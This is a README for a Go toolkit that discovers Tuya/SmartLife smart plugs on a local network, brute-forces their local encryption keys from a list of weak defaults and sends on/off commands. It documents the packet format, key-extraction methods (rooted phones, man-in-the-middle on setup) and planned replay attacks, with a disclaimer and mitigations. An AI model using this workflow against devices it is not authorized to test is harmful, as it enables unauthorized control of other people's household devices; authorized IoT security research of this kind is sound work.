# SmartLife Plug Reverse Engineering & Exploit Framework

A comprehensive Go toolkit for discovering, analyzing, and exploiting Tuya-based SmartLife smart plugs on local WiFi networks.

## ⚠️ Legal Disclaimer

**USE ONLY ON DEVICES YOU OWN OR HAVE EXPLICIT PERMISSION TO TEST**

This tool is for authorized security research and testing purposes only.

## Features

- 🔍 Device discovery via mDNS/Bonjour
- 🔓 Local key extraction and brute-forcing
- 📡 Tuya protocol implementation (AES-128-ECB)
- ⚡ Command injection (on/off, DPS control)
- 🎯 Protocol analysis and packet decoding
- 🐛 Vulnerability detection

## Architecture

```
smartlife-exploit/
├── cmd/
│   ├── scanner/          # Discovery tool
│   ├── capture/          # Traffic capture (TODO)
│   └── exploit/          # Exploitation tool
├── internal/
│   ├── protocol/         # Tuya protocol implementation
│   ├── discovery/        # mDNS/broadcast discovery
│   ├── exploit/          # Exploitation engines
│   └── models/           # Data structures
└── pkg/
    ├── logger/           # Logging utilities
    └── utils/            # Network utilities
```

## Installation

```bash
cd smartlife-exploit

# Build discovery tool
go build -o smartlife-scanner cmd/scanner/main.go

# Build exploitation tool
go build -o smartlife-exploit cmd/exploit/main.go
```

## Quick Start

### 1. Discover Devices

```bash
./smartlife-scanner discover --timeout 15s
```

Output:
```
📱 Found 2 SmartLife devices:

Device #1
   IP: 192.168.1.50:6668
   Device ID: bf123abc456def78
   Status: online

Device #2
   IP: 192.168.1.51:6668
   Device ID: bf987xyz654abc12
   Status: online
```

### 2. Brute Force Local Key

```bash
./smartlife-exploit brute-force \
  --ip 192.168.1.50 \
  --device-id bf123abc456def78
```

Output:
```
✅ Found valid key: 0123456789abcdef
```

### 3. Test a Key

```bash
./smartlife-exploit test-key \
  --ip 192.168.1.50 \
  --device-id bf123abc456def78 \
  --key 0123456789abcdef
```

### 4. Send Commands

```bash
# Turn ON
./smartlife-exploit command on \
  --ip 192.168.1.50 \
  --device-id bf123abc456def78 \
  --key 0123456789abcdef

# Turn OFF
./smartlife-exploit command off \
  --ip 192.168.1.50 \
  --device-id bf123abc456def78 \
  --key 0123456789abcdef
```

## Tuya Protocol Overview

### Packet Structure

```
┌─────────────────────────────────────────────────────┐
│ Header (16 bytes)                                   │
├─────────────────────────────────────────────────────┤
│ Magic: 0x000055AA (4 bytes)                         │
│ Sequence: uint32 (4 bytes)                          │
│ Command: uint32 (4 bytes)                           │
│ Payload Length: uint32 (4 bytes)                    │
├─────────────────────────────────────────────────────┤
│ Encrypted Payload (variable)                        │
│   └─ JSON DPS command                               │
├─────────────────────────────────────────────────────┤
│ CRC32: uint32 (4 bytes)                             │
│ Suffix: 0x0000AA55 (4 bytes)                        │
└─────────────────────────────────────────────────────┘
```

### Encryption

- **Algorithm:** AES-128-ECB
- **Key:** 16-byte local key (device-specific)
- **Padding:** PKCS7

### DPS (Device Property Set)

Common DPS keys for smart plugs:

- `"1"`: On/Off (boolean)
- `"5"`: Power State feedback
- `"6"`: Energy consumption (mWh)
- `"7"`: Current (mA)
- `"8"`: Voltage (V)

Example DPS command:
```json
{
  "devId": "bf123abc456def78",
  "dps": {
    "1": true
  },
  "t": 1638360000
}
```

## Common Local Keys

The tool tests these default/weak keys:

- `0000000000000000`
- `1111111111111111`
- `ffffffffffffffff`
- Plus MD5-derived variants

## Command Reference

### smartlife-scanner

**discover** - Discover devices on network
```bash
smartlife-scanner discover [flags]

Flags:
  --timeout duration   Discovery timeout (default 10s)
  -v, --verbose        Verbose output
```

### smartlife-exploit

**test-key** - Test if a local key is valid
```bash
smartlife-exploit test-key --ip IP --device-id ID --key KEY

Required:
  --ip string         Target IP address
  --device-id string  Device ID
  --key string        Local key (hex)
```

**brute-force** - Brute force local key
```bash
smartlife-exploit brute-force --ip IP --device-id ID

Required:
  --ip string         Target IP address
  --device-id string  Device ID
```

**command on/off** - Send ON/OFF command
```bash
smartlife-exploit command on|off --ip IP --device-id ID --key KEY

Required:
  --ip string         Target IP address
  --device-id string  Device ID
  --key string        Local key (hex)
```

## How to Get Device ID

1. Use the scanner to discover devices
2. Or check your Tuya/SmartLife mobile app
3. Or sniff network traffic during app communication

## How to Get Local Key

**Method 1:** Brute force with this tool
```bash
./smartlife-exploit brute-force --ip 192.168.1.50 --device-id <ID>
```

**Method 2:** Extract from mobile app  
- Android: Root device, dump app data
- iOS: Jailbreak, access keychain

**Method 3:** Man-in-the-middle attack on initial setup

## Known Vulnerabilities

This framework helps identify:

- **WEAK_KEY**: Default or predictable local keys
- **REPLAY_ATTACK**: Lack of proper sequence validation
- **NO_VALIDATION**: Missing cryptographic validation

## Development Status

**Implemented (MVP):**
- ✅ Protocol implementation (encryption, CRC, packet parsing)
- ✅ mDNS discovery
- ✅ Key testing and brute force
- ✅ Basic command injection (on/off)

**TODO:**
- ⏳ UDP broadcast discovery
- ⏳ Traffic capture and analysis
- ⏳ Command replay attacks
- ⏳ Firmware analysis tools
- ⏳ Advanced DPS commands (brightness, color, etc.)

## Building for Different Platforms

```bash
# Linux
go build -o smartlife-exploit cmd/exploit/main.go

# ARM (Flipper Zero, Raspberry Pi)
GOOS=linux GOARCH=arm GOARM=7 go build -o smartlife-exploit-arm cmd/exploit/main.go

# Windows
GOOS=windows GOARCH=amd64 go build -o smartlife-exploit.exe cmd/exploit/main.go
```

## Troubleshooting

### No devices found
- Ensure devices are on the same network segment
- Check if mDNS/Bonjour is working (`avahi-browse -a`)
- Try increasing timeout: `--timeout 30s`

### Key brute force fails
- Device may have custom key derivation
- Try capturing traffic from mobile app
- Some devices use protocol 3.3+ (different encryption)

### Commands not working
- Verify device ID and key are correct
- Check if device is online (try test-key first)
- Some devices require specific DPS key formats

## Security Implications

If your SmartLife devices are vulnerable:

1. **Weak keys** allow unauthorized control
2. **Replay attacks** can turn devices on/off
3. **No authentication** on local network

**Mitigations:**
- Use strong, random local keys
- Network segmentation (IoT VLAN)
- Firewall rules blocking port 6668
- Regular firmware updates

## Research & References

- Tuya Protocol Documentation (reverse engineered)
- [tuyacloud](https://github.com/codetheweb/tuyacloud)
- [python-tuya](https://github.com/clach04/python-tuya)

## Contributing

Contributions welcome for:
- Additional exploit techniques
- Protocol version 3.3+ support
- More DPS command builders
- Firmware analysis tools

## License

For educational and authorized security testing only.
